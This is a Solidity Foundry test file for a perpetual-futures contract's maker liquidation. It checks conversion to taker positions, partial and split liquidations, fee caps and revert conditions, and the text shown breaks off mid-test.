// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity 0.8.30;

import {IPerp} from "src/interfaces/IPerp.sol";
import {Base} from "../../UnitBase.sol";
import {Perp} from "src/Perp.sol";
import {Vm} from "forge-std/Vm.sol";
import {SafeTransferLib} from "@solady/src/utils/SafeTransferLib.sol";
import "src/libraries/Constants.sol";
import {Errors} from "src/libraries/Errors.sol";
import "src/libraries/Structs.sol";
import {console2} from "forge-std/console2.sol";
import {FixedPointMathLib} from "@solady/src/utils/FixedPointMathLib.sol";
import {SafeCastLib} from "@solady/src/utils/SafeCastLib.sol";
import {FlatFees, FlatMarginRatios, SettableMarginRatios, WidePriceImpact} from "../../utils/PerpTestModules.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {LiquidityAmounts as LiqAmts} from "@uniswap/v4-core/test/utils/LiquidityAmounts.sol";
import {SqrtPriceMath} from "@uniswap/v4-core/src/libraries/SqrtPriceMath.sol";
import {Fees as ProductionFees} from "../../../src/modules/Fees.sol";
import {Funding as ProductionFunding} from "../../../src/modules/Funding.sol";
import {Pricing as ProductionPricing} from "../../../src/modules/Pricing.sol";
import {PriceImpact as ProductionPriceImpact} from "../../../src/modules/PriceImpact.sol";

contract LiquidateMakerTest is Base {
    using SafeTransferLib for address;
    using SafeCastLib for *;
    using FixedPointMathLib for *;

    Perp public perp;
    uint256 public makerPos1Id;
    uint256 public makerPos2Id;

    function setUp() public override {
        super.setUp();
        perp = Perp(
            PERP_FACTORY.createPerp(
                PERP_OWNER, address(marketGovernor), modules, EMA_WINDOW, LATENCY, PERP_SALT, openWithdrawalConfig()
            )
        );

        deal(USDC, MAKER_1_OPENER, MAKER_1_MARGIN);
        vm.startPrank(MAKER_1_OPENER);
        USDC.safeApprove(address(perp), MAKER_1_MARGIN);
        makerPos1Id = perp.openMaker(maker1Params);
        vm.stopPrank();

        deal(USDC, MAKER_2_OPENER, MAKER_2_MARGIN);
        vm.startPrank(MAKER_2_OPENER);
        USDC.safeApprove(address(perp), MAKER_2_MARGIN);
        makerPos2Id = perp.openMaker(maker2Params);
        vm.stopPrank();
    }

    function test_liquidateMaker_ConvertsToTaker() public {
        uint256 liquidationFeeRecipientBalanceBefore = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT);

        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();

        skip(1 hours);
        perp.touch();

        skip(1 weeks);
        perp.touch();

        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, fullMakerLiquidity(makerPos1Id));

        Position memory maker1PosAfter = position(perp, makerPos1Id);
        Maker memory maker1After = makerDetails(perp, makerPos1Id);
        Taker memory taker1After = takerDetails(perp, makerPos1Id);
        assertEq(maker1After.liquidity, 0);
        assertTrue(maker1PosAfter.delta.amount0() != 0);
        assertTrue(maker1PosAfter.delta.amount1() != 0);
        assertTrue(taker1After.lastLongUtilPaymentsX96 != 0 || taker1After.lastShortUtilPaymentsX96 != 0);
        assertGt(USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT), liquidationFeeRecipientBalanceBefore);
        uint128 badDebtAfter = perp.solvencyState().badDebt;
        assertEq(badDebtAfter, 0);
    }

    function test_liquidateMaker_PreservesResidualUsdWithoutBadDebt() public {
        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();

        skip(1 hours);
        perp.touch();

        skip(1 weeks);
        perp.touch();

        uint80 insuranceBefore = perp.feeFund().insurance;
        uint128 badDebtBefore = perp.solvencyState().badDebt;

        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, fullMakerLiquidity(makerPos1Id));

        Position memory maker1PosAfter = position(perp, makerPos1Id);
        assertEq(perp.feeFund().insurance, insuranceBefore);
        assertEq(perp.solvencyState().badDebt, badDebtBefore);
        assertGt(maker1PosAfter.margin, 0);
        assertTrue(maker1PosAfter.delta.amount0() != 0);
        assertTrue(maker1PosAfter.delta.amount1() != 0);
    }

    function test_liquidateMaker_Partial() public {
        uint256 liquidationFeeRecipientBalanceBefore = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT);

        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();

        skip(1 hours);
        perp.touch();

        skip(1 weeks);
        perp.touch();

        Position memory maker1PosBefore = position(perp, makerPos1Id);
        Maker memory maker1Before = makerDetails(perp, makerPos1Id);
        Capacity memory capBefore = perp.capacity();
        uint128 liquidityAmount = maker1Before.liquidity / 10;

        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, liquidityAmount);

        Position memory maker1PosAfter = position(perp, makerPos1Id);
        Maker memory maker1After = makerDetails(perp, makerPos1Id);
        Capacity memory capAfter = perp.capacity();
        assertEq(maker1After.liquidity, maker1Before.liquidity - liquidityAmount);
        assertLt(maker1PosAfter.margin, maker1PosBefore.margin);
        assertLe(capAfter.long, capBefore.long);
        assertLe(capAfter.short, capBefore.short);
        uint256 paid = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT) - liquidationFeeRecipientBalanceBefore;
        assertGt(paid, 0);
        assertEq(perp.positionOwner(makerPos1Id), MAKER_1_HOLDER);
    }

    function test_liquidateMaker_PartialSucceedsWhenFullCloseExceedsCapacity() public {
        uint128 longCap = perp.capacity().long;
        taker1Params.perpDelta = longCap.toInt256() * 3 / 5;

        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 5 / 4);
        perp.touch();

        skip(1 hours);
        perp.touch();

        skip(1 weeks);
        perp.touch();

        uint128 fullAmount = fullMakerLiquidity(makerPos1Id);
        vm.expectRevert(Errors.ShortCloseCapacityExceeded.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, fullAmount);

        uint128 partialAmount = fullAmount / 100;
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, partialAmount);

        Maker memory maker1After = makerDetails(perp, makerPos1Id);
        assertEq(maker1After.liquidity, fullAmount - partialAmount);
    }

    function test_liquidateMaker_Reverts_PositionDoesNotExist() public {
        vm.expectRevert(Errors.PositionDoesNotExist.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos2Id + 1, LIQUIDATION_FEE_RECIPIENT, 1);
    }

    function test_liquidateMaker_Reverts_NonMakerPosition() public {
        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        uint256 taker1PosId = perp.openTaker(taker1Params);
        vm.stopPrank();

        vm.expectRevert(Errors.NonMakerPosition.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(taker1PosId, LIQUIDATION_FEE_RECIPIENT, 1);
    }

    function test_liquidateMaker_Reverts_NotLiquidatable() public {
        uint128 liquidityAmount = fullMakerLiquidity(makerPos1Id);
        vm.expectRevert(Errors.NotLiquidatable.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, liquidityAmount);
    }

    function test_liquidateMaker_IncludesLiquidationFeeInEligibility() public {
        Perp highLiqFeePerp = deployPerpWithLiqFee(1e6, "maker-high-liq-fee");

        deal(USDC, MAKER_1_OPENER, MAKER_1_MARGIN);
        vm.startPrank(MAKER_1_OPENER);
        USDC.safeApprove(address(highLiqFeePerp), MAKER_1_MARGIN);
        uint256 highLiqFeeMakerPosId = highLiqFeePerp.openMaker(maker1Params);
        vm.stopPrank();

        vm.prank(LIQUIDATOR);
        highLiqFeePerp.liquidateMaker(
            highLiqFeeMakerPosId,
            LIQUIDATION_FEE_RECIPIENT,
            fullMakerLiquidity(highLiqFeePerp, highLiqFeeMakerPosId) / 2
        );
    }

    function test_liquidateMaker_Conversion_CapsFeeAboveResidualBuffer() public {
        Perp highLiqFeePerp = deployPerpWithLiqFee(1e6, "maker-conv-cap");

        deal(USDC, MAKER_1_OPENER, MAKER_1_MARGIN);
        vm.startPrank(MAKER_1_OPENER);
        USDC.safeApprove(address(highLiqFeePerp), MAKER_1_MARGIN);
        uint256 highLiqFeeMakerPosId = highLiqFeePerp.openMaker(maker1Params);
        vm.stopPrank();

        deal(USDC, MAKER_2_OPENER, MAKER_2_MARGIN);
        vm.startPrank(MAKER_2_OPENER);
        USDC.safeApprove(address(highLiqFeePerp), MAKER_2_MARGIN);
        highLiqFeePerp.openMaker(maker2Params);
        vm.stopPrank();

        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(highLiqFeePerp), TAKER_1_MARGIN);
        highLiqFeePerp.openTaker(taker1Params);
        vm.stopPrank();

        // a healthy maker's value never exceeds its equity, so the 100% fee only outruns what the position can
        // pay once a mark move against its uncovered short has marked its equity below its value
        updateBeacon(INITIAL_INDEX * 5 / 2);

        PositionPreview memory before = highLiqFeePerp.previewPosition(highLiqFeeMakerPosId);
        assertGt(before.nominalLiqFee, 0);
        assertLt(before.nominalLiqFee, before.value, "nominal excludes the residual taker value");
        assertLt(
            before.equity, before.nominalLiqFee.toInt256(), "marked equity must sit below nominal for the cap to bind"
        );
        (, uint256 reserve) = _residualAfterFullRemoval(highLiqFeePerp, highLiqFeeMakerPosId, before.markPrice);
        assertGt(before.equity, reserve.toInt256(), "equity above the residual's buffer, so part of it is payable");

        uint128 badDebtBefore = highLiqFeePerp.solvencyState().badDebt;
        uint80 insuranceBefore = highLiqFeePerp.feeFund().insurance;
        uint256 recipientBefore = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT);

        vm.recordLogs();
        vm.prank(LIQUIDATOR);
        highLiqFeePerp.liquidateMaker(
            highLiqFeeMakerPosId, LIQUIDATION_FEE_RECIPIENT, fullMakerLiquidity(highLiqFeePerp, highLiqFeeMakerPosId)
        );
        uint256 eventFee =
            _liqFeeFromLogs(address(highLiqFeePerp), vm.getRecordedLogs(), IPerp.MakerLiquidated.selector);

        Position memory convertedPos = position(highLiqFeePerp, highLiqFeeMakerPosId);
        Maker memory makerAfter = makerDetails(highLiqFeePerp, highLiqFeeMakerPosId);
        assertEq(makerAfter.liquidity, 0);
        assertTrue(convertedPos.delta.amount0() != 0, "converted, not true-closed");
        assertEq(highLiqFeePerp.solvencyState().badDebt, badDebtBefore, "no bad debt booked at conversion");
        assertEq(highLiqFeePerp.feeFund().insurance, insuranceBefore, "reward did not consume insurance");

        uint256 paid = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT) - recipientBefore;
        assertEq(eventFee, paid);
        assertEq(paid, before.payableLiqFee, "preview mirrors the reserved cap");
        assertEq(paid, (before.equity - reserve.toInt256()).toUint256(), "fee takes only the equity above the buffer");
        assertLt(paid, before.nominalLiqFee, "paid less than notional-based nominal");
        assertGt(paid, 0);

        PositionPreview memory afterPv = highLiqFeePerp.previewPosition(highLiqFeeMakerPosId);
        (, uint24 takerLiqMr,) = MARGIN_RATIOS.takerMarginRatios();
        assertEq(
            afterPv.equity,
            afterPv.value.fullMulDivUp(takerLiqMr, E6).toInt256(),
            "the residual keeps exactly its taker liquidation buffer"
        );

        assertTrue(afterPv.liquidatable, "a buffer-only convert is still taker-liquidatable");
        vm.prank(LIQUIDATOR);
        highLiqFeePerp.liquidateTaker(
            highLiqFeeMakerPosId, LIQUIDATION_FEE_RECIPIENT, int256(convertedPos.delta.amount0()).abs().toUint128()
        );
        assertEq(highLiqFeePerp.positionOwner(highLiqFeeMakerPosId), address(0));
    }

    /// @dev Inside the residual's taker liquidation buffer the conversion fee is zero, so the residual's forced close
    /// is paid from equity, not insurance or bad debt.
    function test_liquidateMaker_Conversion_FeeNeverTakesResidualBuffer() public {
        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        // mark moves against maker 1's uncovered short; once the EMAs settle, funding erodes equity to just below
        // the nominal fee (minute steps keep it above the residual's closing costs)
        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();
        skip(1 days);
        perp.touch();
        int256 nominal = perp.previewPosition(makerPos1Id).nominalLiqFee.toInt256();
        _erodeUntilEquityBelow(makerPos1Id, nominal + 5e6, 1 hours);
        _erodeUntilEquityBelow(makerPos1Id, nominal, 1 minutes);

        PositionPreview memory before = perp.previewPosition(makerPos1Id);
        (, uint256 reserve) = _residualAfterFullRemoval(perp, makerPos1Id, before.markPrice);
        assertGt(before.equity, 0, "equity is still positive");
        assertLt(before.equity, before.nominalLiqFee.toInt256(), "equity sits below the nominal fee");
        assertLt(before.equity, reserve.toInt256(), "equity sits inside the residual's buffer");
        assertEq(before.payableLiqFee, 0, "preview reports no payable fee");

        uint80 insuranceBefore = perp.feeFund().insurance;
        uint128 badDebtBefore = perp.solvencyState().badDebt;
        uint256 recipientBefore = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT);

        uint256 makerFee = _liquidateMakerFee(makerPos1Id, fullMakerLiquidity(makerPos1Id));
        assertEq(makerFee, 0, "fee cannot take equity inside the buffer");
        assertEq(USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT), recipientBefore);

        PositionPreview memory converted = perp.previewPosition(makerPos1Id);
        assertFalse(converted.isMaker, "converted");
        assertEq(converted.equity, before.equity, "converted equity is untouched");
        assertTrue(converted.liquidatable, "residual is liquidatable as a taker");

        Position memory pos = position(perp, makerPos1Id);
        vm.recordLogs();
        // the residual's close realizes no deficit
        vm.expectEmit(false, false, false, false, address(perp), 0);
        emit IPerp.BadDebtAccounted(0, 0, 0, 0);
        vm.prank(LIQUIDATOR);
        perp.liquidateTaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, int256(pos.delta.amount0()).abs().toUint128());
        uint256 takerFee = _liqFeeFromLogs(address(perp), vm.getRecordedLogs(), IPerp.TakerLiquidated.selector);

        assertEq(perp.positionOwner(makerPos1Id), address(0), "residual closed");
        assertGt(takerFee, 0, "the retained equity pays the residual's own liquidator");
        // the close's own insurance fee share is credited, so the bucket can only have grown
        assertGe(perp.feeFund().insurance, insuranceBefore, "insurance not consumed");
        assertEq(perp.solvencyState().badDebt, badDebtBefore, "no bad debt");
    }

    /// @dev Partials reserve the same buffer, so partial + partial + convert extracts no more than one shot and leaves
    /// the residual the same buffer (up to V4 removal-rounding dust per step).
    function test_liquidateMaker_SplitLiquidationCannotDrainResidualBuffer() public {
        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();
        skip(1 days);
        perp.touch();
        PositionPreview memory before = perp.previewPosition(makerPos1Id);
        (, uint256 reserve) = _residualAfterFullRemoval(perp, makerPos1Id, before.markPrice);
        // just below reserve + nominal, where the one-shot cap binds, yet above liqFee x value so partials still
        // improve health
        _erodeUntilEquityBelow(makerPos1Id, (reserve + before.nominalLiqFee).toInt256() - 0.2e6, 10 minutes);
        uint256 snapshot = vm.snapshotState();

        uint256 oneShotFee = _liquidateMakerFee(makerPos1Id, fullMakerLiquidity(makerPos1Id));
        int256 oneShotEquity = perp.previewPosition(makerPos1Id).equity;
        assertEq(oneShotEquity, reserve.toInt256(), "one shot leaves exactly the buffer");
        vm.revertToState(snapshot);

        uint256 splitFee = _liquidateMakerFee(makerPos1Id, fullMakerLiquidity(makerPos1Id) / 2);
        splitFee += _liquidateMakerFee(makerPos1Id, fullMakerLiquidity(makerPos1Id) / 2);
        splitFee += _liquidateMakerFee(makerPos1Id, fullMakerLiquidity(makerPos1Id));
        PositionPreview memory split = perp.previewPosition(makerPos1Id);
        assertFalse(split.isMaker, "converted");
        assertLe(splitFee, oneShotFee + SPLIT_DUST_TOLERANCE, "split cannot extract more than one shot");
        assertGe(split.equity, reserve.toInt256() - SPLIT_DUST_TOLERANCE.toInt256(), "split keeps the buffer");
    }

    function test_liquidateMaker_TrueClose_CapsFeeAtCashEquity() public {
        Perp highLiqFeePerp = deployPerpWithLiqFee(2e6, "maker-true-close");

        OpenMakerParams memory belowRange = maker1Params;
        belowRange.tickLower = 36000;
        belowRange.tickUpper = 36990;
        belowRange.liquidity = 220_000_000;

        deal(USDC, MAKER_1_OPENER, MAKER_1_MARGIN);
        vm.startPrank(MAKER_1_OPENER);
        USDC.safeApprove(address(highLiqFeePerp), MAKER_1_MARGIN);
        uint256 posId = highLiqFeePerp.openMaker(belowRange);
        vm.stopPrank();

        PositionPreview memory before = highLiqFeePerp.previewPosition(posId);
        assertTrue(before.liquidatable);
        uint256 recipientBefore = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT);
        uint256 ownerBefore = USDC.balanceOf(MAKER_1_HOLDER);
        uint128 badDebtBefore = highLiqFeePerp.solvencyState().badDebt;

        vm.recordLogs();
        vm.prank(LIQUIDATOR);
        highLiqFeePerp.liquidateMaker(posId, LIQUIDATION_FEE_RECIPIENT, fullMakerLiquidity(highLiqFeePerp, posId));
        uint256 eventFee =
            _liqFeeFromLogs(address(highLiqFeePerp), vm.getRecordedLogs(), IPerp.MakerLiquidated.selector);

        uint256 paid = USDC.balanceOf(LIQUIDATION_FEE_RECIPIENT) - recipientBefore;
        uint256 ownerPaid = USDC.balanceOf(MAKER_1_HOLDER) - ownerBefore;
        assertEq(eventFee, paid);
        assertEq(highLiqFeePerp.positionOwner(posId), address(0), "true close burns the position");
        assertEq(highLiqFeePerp.solvencyState().badDebt, badDebtBefore);
        assertLt(paid, before.nominalLiqFee);
        assertGt(paid, 0);
        assertEq(ownerPaid, 0, "cap takes remaining cash");
    }

    function test_liquidateMaker_Reverts_ZeroLiquidityAmount() public {
        vm.expectRevert(Errors.ZeroLiquidity.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, 0);
    }

    function test_liquidateMaker_Reverts_AmountTooLarge() public {
        uint128 liquidityAmount = fullMakerLiquidity(makerPos1Id) + 1;
        vm.expectRevert(Errors.MaxAmtExceeded.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, liquidityAmount);
    }

    function test_liquidateMaker_Reverts_NegativeResidualMargin() public {
        uint128 longCap = perp.capacity().long;
        taker1Params.perpDelta = longCap.toInt256() * 3 / 5;

        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();

        skip(1 hours);
        perp.touch();

        skip(2 weeks);
        perp.touch();

        uint128 liquidityAmount = fullMakerLiquidity(makerPos1Id) / 100;
        vm.expectRevert(Errors.NegativeMargin.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, liquidityAmount);
    }

    function test_liquidateMaker_Reverts_ConversionExceedsShortCloseCapacity() public {
        uint128 longCap = perp.capacity().long;
        taker1Params.perpDelta = longCap.toInt256() * 3 / 5;

        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();

        skip(1 hours);
        perp.touch();

        skip(2 weeks);
        perp.touch();

        uint128 liquidityAmount = fullMakerLiquidity(makerPos1Id);

        vm.expectRevert(Errors.ShortCloseCapacityExceeded.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, liquidityAmount);
    }

    function test_liquidateMaker_AllowedAboveEconomicCapacity() public {
        uint128 shortCap = perp.capacity().short;
        taker2Params.perpDelta = -shortCap.toInt256() * 3 / 5;

        deal(USDC, TAKER_2_OPENER, TAKER_2_MARGIN);
        vm.startPrank(TAKER_2_OPENER);
        USDC.safeApprove(address(perp), TAKER_2_MARGIN);
        perp.openTaker(taker2Params);
        vm.stopPrank();

        updateBeacon(INITIAL_INDEX * 1 / 2);
        perp.touch();

        skip(1 hours);
        perp.touch();

        skip(2 weeks);
        perp.touch();

        uint128 liquidityAmount = fullMakerLiquidity(makerPos1Id);

        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, liquidityAmount);
        assertEq(perp.makerDetails(makerPos1Id).liquidity, 0);
        assertGt(perp.openInterest().short, perp.capacity().short);
    }

    function test_liquidateMaker_SplitFeesTelescope_LongResidual() public {
        _openLongResidualLiquidatableMaker();

        _assertSplitFeesTelescope(makerPos1Id, _shares([10, 10, 0, 0]));
        _assertSplitFeesTelescope(makerPos1Id, _shares([5, 5, 5, 5]));
        // ends in a conversion
        _assertSplitFeesTelescope(makerPos1Id, _shares([30, 70, 0, 0]));
    }

    function test_liquidateMaker_SplitFeesTelescope_ShortResidual() public {
        deal(USDC, TAKER_1_OPENER, TAKER_1_MARGIN);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), TAKER_1_MARGIN);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        // the long taker leaves the maker an uncovered short residual; funding erodes it to liquidatable
        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();

        uint128 liquidity = fullMakerLiquidity(makerPos1Id);
        vm.prank(MAKER_1_HOLDER);
        perp.adjustMaker(
            AdjustMakerParams({
                posId: makerPos1Id,
                marginDelta: 0,
                liquidityDelta: -int128(liquidity * 7 / 10),
                amt0Limit: 0,
                amt1Limit: 0,
                deadline: EXPIRE_AFTER
            })
        );

        _erodeUntilHealthBelow(makerPos1Id, 0.4e6, 1 hours);

        Position memory shortPos = position(perp, makerPos1Id);
        Maker memory shortMaker = makerDetails(perp, makerPos1Id);
        (, uint160 sqrtAmmPrice,,) = perp.poolState();
        (uint256 rangePerps, uint256 rangeUsd) = LiqAmts.getAmountsForLiquidity(
            sqrtAmmPrice,
            TickMath.getSqrtPriceAtTick(shortMaker.tickLower),
            TickMath.getSqrtPriceAtTick(shortMaker.tickUpper),
            shortMaker.liquidity
        );
        assertGt(shortPos.delta.amount0().abs(), rangePerps, "short residual must be uncovered");
        uint256 markPrice = perp.previewPosition(makerPos1Id).markPrice;
        uint256 rangeValue = rangePerps.fullMulDiv(markPrice, Q96) + rangeUsd;
        uint256 uncoveredValue = shortPos.delta.amount0().abs().zeroFloorSub(rangePerps).fullMulDiv(markPrice, Q96);
        assertLt(uncoveredValue, rangeValue, "range inventory must initially determine maker value");
        assertGt(uncoveredValue * 2, rangeValue, "uncovered short must dominate after the first half-removal");

        _assertSplitFeesTelescope(makerPos1Id, _shares([50, 50, 0, 0]));
        _assertSplitFeesTelescope(makerPos1Id, _shares([30, 30, 40, 0]));
    }

    function test_liquidateMaker_SplitFeesTelescope_CapacityConstrained() public {
        _openLongResidualLiquidatableMaker();

        // Maker 2 withdraws enough liquidity that only partial maker 1 removals fit.
        Maker memory maker1 = makerDetails(perp, makerPos1Id);
        Maker memory maker2 = makerDetails(perp, makerPos2Id);
        (, uint128 shortClose) = perp.physicalCloseCapacity();
        uint128 headroom = shortClose - perp.openInterest().short;
        uint128 targetHeadroom = rawCapacity(perp, maker1).long / 2;
        uint128 maker2Removal =
            uint128(uint256(maker2.liquidity) * (headroom - targetHeadroom) / rawCapacity(perp, maker2).long) + 1;
        vm.prank(MAKER_2_HOLDER);
        perp.adjustMaker(
            AdjustMakerParams({
                posId: makerPos2Id,
                marginDelta: 0,
                liquidityDelta: -int128(maker2Removal),
                amt0Limit: 0,
                amt1Limit: 0,
                deadline: EXPIRE_AFTER
            })
        );

        uint128 fullAmount = fullMakerLiquidity(makerPos1Id);
        vm.expectRevert(Errors.ShortCloseCapacityExceeded.selector);
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, fullAmount);

        _assertSplitFeesTelescope(makerPos1Id, _shares([10, 10, 0, 0]));
        _assertSplitFeesTelescope(makerPos1Id, _shares([5, 5, 5, 5]));
    }

    function test_liquidateMaker_SplitFeesDoNotChargeAmount0RoundingLoss() public {
        _openLongResidualLiquidatableMaker();

        FlatMarginRatios highMakerLiq = new FlatMarginRatios(1e6, 0.999999e6, 0.8e6, 0.1e6, 0.05e6, 0.02e6);
        vm.prank(address(marketGovernor));
        perp.setMarginRatiosModule(highMakerLiq);
        updateBeacon(MAX_INDEX_X96);
        assertTrue(perp.previewPosition(makerPos1Id).liquidatable, "high-mark maker must be liquidatable");

        Maker memory maker = makerDetails(perp, makerPos1Id);
        (, uint160 sqrtAmmPrice,,) = perp.poolState();
        uint160 sqrtPl = TickMath.getSqrtPriceAtTick(maker.tickLower);
        uint160 sqrtPu = TickMath.getSqrtPriceAtTick(maker.tickUpper);
        uint128 splitLiquidity;
        uint256 splitPerps;
        uint256 oneShotPerps;
        for (uint128 candidate = 10_000_000; candidate < 10_001_000; ++candidate) {
            (splitPerps,) = LiqAmts.getAmountsForLiquidity(sqrtAmmPrice, sqrtPl, sqrtPu, candidate);
            (oneShotPerps,) = LiqAmts.getAmountsForLiquidity(sqrtAmmPrice, sqrtPl, sqrtPu, candidate * 2);
            if (oneShotPerps == splitPerps * 2 + 1) {
                splitLiquidity = candidate;
                break;
            }
        }
        assertGt(splitLiquidity, 0, "no amount0-rounding counterexample found");
        assertEq(oneShotPerps, splitPerps * 2 + 1, "setup must lose one perp atom only when split");

        uint256 snapshot = vm.snapshotState();
        uint256 splitFee = _liquidateMakerFee(makerPos1Id, splitLiquidity);
        splitFee += _liquidateMakerFee(makerPos1Id, splitLiquidity);
        vm.revertToState(snapshot);

        uint256 oneShotFee = _liquidateMakerFee(makerPos1Id, splitLiquidity * 2);
        vm.revertToState(snapshot);

        assertLe(splitFee, oneShotFee + FEE_ROUNDING_TOLERANCE_PER_CALL * 2, "split fee charged pool-rounding PnL loss");
    }

    /// @dev Maker fee plus the converted residual's taker fee charges the whole value once.
    function test_liquidateMaker_ResidualFeeChargedOnceAcrossConversion() public {
        // deep liquidity keeps the residual's forced close cheap enough to pay its full fee
        OpenMakerParams memory deepParams = maker2Params;
        deepParams.liquidity = 700_000_000;
        deepParams.margin = 1000e6;
        deal(USDC, MAKER_2_OPENER, deepParams.margin);
        vm.startPrank(MAKER_2_OPENER);
        USDC.safeApprove(address(perp), deepParams.margin);
        perp.openMaker(deepParams);
        vm.stopPrank();

        taker1Params.perpDelta = 2e6;
        taker1Params.margin = 30e6;
        taker1Params.maxTotalFee = boundUSwapFee(taker1Params.perpDelta);
        deal(USDC, TAKER_1_OPENER, taker1Params.margin);
        vm.startPrank(TAKER_1_OPENER);
        USDC.safeApprove(address(perp), taker1Params.margin);
        perp.openTaker(taker1Params);
        vm.stopPrank();

        // neither cap binds: the maker fee clears the reserved buffer and the residual still pays its own fee
        updateBeacon(INITIAL_INDEX * 3 / 2);
        perp.touch();
        skip(1 days);
        perp.touch();
        PositionPreview memory makerBefore = perp.previewPosition(makerPos1Id);
        (uint256 residualVal, uint256 reserve) = _residualAfterFullRemoval(perp, makerPos1Id, makerBefore.markPrice);
        // below maker nominal + taker nominal + reserve, so the converted residual is liquidatable
        _erodeUntilEquityBelow(
            makerPos1Id,
            (makerBefore.nominalLiqFee + residualVal.fullMulDiv(FEES.liqFee(), E6) + reserve).toInt256(),
            5 minutes
        );
        makerBefore = perp.previewPosition(makerPos1Id);
        assertGe(makerBefore.equity - reserve.toInt256(), makerBefore.nominalLiqFee.toInt256(), "reserve does not bind");
        uint256 makerFee = _liquidateMakerFee(makerPos1Id, fullMakerLiquidity(makerPos1Id));
        assertEq(makerFee, makerBefore.nominalLiqFee, "maker fee is the preview's uncapped nominal");

        PositionPreview memory takerBefore = perp.previewPosition(makerPos1Id);
        assertFalse(takerBefore.isMaker, "converted");
        assertTrue(takerBefore.liquidatable, "residual is liquidatable as a taker");
        Position memory converted = position(perp, makerPos1Id);
        vm.recordLogs();
        vm.prank(LIQUIDATOR);
        perp.liquidateTaker(makerPos1Id, LIQUIDATION_FEE_RECIPIENT, int256(converted.delta.amount0()).abs().toUint128());
        uint256 takerFee = _liqFeeFromLogs(address(perp), vm.getRecordedLogs(), IPerp.TakerLiquidated.selector);
        assertEq(takerFee, takerBefore.nominalLiqFee, "taker fee is the preview's uncapped nominal");
